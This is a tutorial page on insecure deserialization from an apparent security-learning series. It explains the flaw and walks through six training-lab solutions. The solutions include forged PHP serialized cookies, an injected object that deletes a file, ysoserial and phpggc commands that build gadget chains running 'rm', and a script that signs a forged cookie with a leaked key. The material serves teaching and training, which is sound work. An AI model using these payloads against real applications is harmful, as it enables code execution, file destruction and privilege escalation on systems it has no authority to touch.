[Home](../README.md) / [All topics](README.md) / Files and server

# Insecure deserialization

> **In plain words:** Rebuilding an object from untrusted data can run hidden code.

You pack a suitcase, send it, and someone unpacks it at the other end. Serialization is packing. Now imagine that the person unpacking follows every instruction they find inside. Let's pack something interesting.

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [Recognize it](#recognize-it) · [Key terms](#key-terms) · [Labs](#labs) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (6)</b></summary>

1. [Change an object](#lab-change-an-object)
2. [Change a data type](#lab-change-a-data-type)
3. [Use an existing feature](#lab-use-an-existing-feature)
4. [Inject an object in PHP](#lab-inject-an-object-in-php)
5. [Java with Apache Commons](#lab-java-with-apache-commons)
6. [PHP with a ready-made chain](#lab-php-with-a-ready-made-chain)

</details>

## So, what is it?

- **Serialization** turns an object into text or bytes, so it can be stored or sent.
- **Deserialization** turns it back into an object.

It becomes insecure when the app does this with data a user can change. The attacker may even send an object of a completely different type.

## Impact: why should you care?

One wrong suitcase, and:

- Remote code execution
- Privilege escalation
- Access to files
- Denial of service

## Recognize it

### PHP

Letters show the type and numbers show the length:

```php
$user->name = "carlos";
$user->isLoggedIn = true;
```

```text
O:4:"User":2:{s:4:"name";s:6:"carlos";s:10:"isLoggedIn";b:1;}
```

### Java

- Starts with `ac ed` in hexadecimal, or `rO0` in Base64.
- In source code, look for `readObject()`.

## Key terms

- **Magic method:** a method that runs automatically, such as Python's `__init__` or PHP's `__destruct`.
- **Gadget:** existing code in the app that helps an attacker reach a goal.
- **Gadget chain:** several gadgets linked together. The attacker controls only the data. All the code is already there.
- **Sink gadget:** the last step, where the damage happens.

A chain in a popular library, such as Apache Commons Collections, may work on any site that uses it.

## Labs

We begin by changing one letter in a cookie, and end with ready-made attack chains.

### Lab: Change an object

**Your goal:** Become an admin and delete `carlos`.

**The method:** The session cookie is a PHP object with an `admin` value.

**Let's do it, step by step**

1. Log in and decode the cookie from URL and Base64.
2. Find `s:5:"admin";b:0;` and change it to `b:1`.
3. Encode it again and use it as your cookie.
4. Open `/admin` and delete `carlos`.

### Lab: Change a data type

**Your goal:** Become the administrator.

**The method:** In PHP 7 and earlier, `0 == "Example string"` is true. So the number zero "matches" the secret token.

**Let's do it, step by step**

1. Decode the cookie.
2. Change the username to `administrator` and its length to 13.
3. Replace the access token with the number zero:

```text
s:12:"access_token";i:0;
```

4. Encode it, use it as your cookie, open `/admin` and delete `carlos`.

### Lab: Use an existing feature

**Your goal:** Delete `/home/carlos/morale.txt`.

**The method:** Deleting an account also deletes the avatar file named in the cookie. You choose the file.

**Let's do it, step by step**

1. Send the delete-account request to Repeater.
2. In the cookie, change `avatar_link` to `/home/carlos/morale.txt` and its length to 23.
3. Send it. The file disappears together with your account.

### Lab: Inject an object in PHP

**Your goal:** Delete `/home/carlos/morale.txt`.

**The method:** A class in the source code deletes a file when its object is destroyed. Send such an object.

**Let's do it, step by step**

1. The page source mentions `/libs/CustomTemplate.php`. Add `~` to read a backup copy: `/libs/CustomTemplate.php~`
2. Find `__destruct()`. It deletes the file at `lock_file_path`.
3. Encode this object with Base64 and URL encoding, and use it as your cookie:

```text
O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}
```

4. Send any request. The file is deleted.

### Lab: Java with Apache Commons

**Your goal:** Delete `/home/carlos/morale.txt`.

**The method:** The library already contains a chain of code that runs commands. **ysoserial** builds the object for you.

**Let's do it, step by step**

1. Check the cookie. Java objects start with `aced 0005`:

```bash
echo "DATA_TO_CHECK" | base64 -d | xxd | head
```

2. Create the payload:

```bash
java -jar ysoserial.jar CommonsCollections4 "rm /home/carlos/morale.txt" | base64 -w 0
```

3. URL-encode the result, use it as the cookie and send it.

**Notes**

- To test safely first, use a command such as `ping YOUR-COLLABORATOR`.
- Java 16 and later need extra `--add-opens` options, which the tool's page lists.
- `URLDNS` confirms deserialization with a DNS lookup only.
- `JRMPClient` makes the server open a TCP connection to an IP address.

### Lab: PHP with a ready-made chain

**Your goal:** Delete `/home/carlos/morale.txt`.

**The method:** The cookie is signed, but the key leaks. **phpggc** builds the object and you sign it.

**Let's do it, step by step**

1. Decode the cookie. It contains an object and a signature.
2. An error shows that the site uses Symfony 4.3.6.
3. Find the secret key on the debug page under `/cgi-bin`.
4. Create the object:

```bash
./phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64 -w 0
```

5. Sign it with this script:

```php
<?php
$object = "OBJECT-GENERATED-BY-PHPGGC";
$secretKey = "LEAKED-SECRET-KEY";
$cookie = urlencode('{"token":"' . $object . '","sig_hmac_sha1":"' . hash_hmac('sha1', $object, $secretKey) . '"}');
echo $cookie;
```

6. Use the output as your session cookie and send a request.

## Mitigation: how do we fix it?

My advice? Don't unpack luggage from strangers:

- Do not deserialize data that users can change.
- If you must, check a signature **before** deserializing.
- Prefer simple formats such as JSON.

---

### Before you go

That's one of the harder topics, and you got through it. Next, a cup that's too small.

Previous: [Server-side request forgery (SSRF)](32-ssrf.md) | Next: [Buffer overflow](34-buffer-overflow.md)
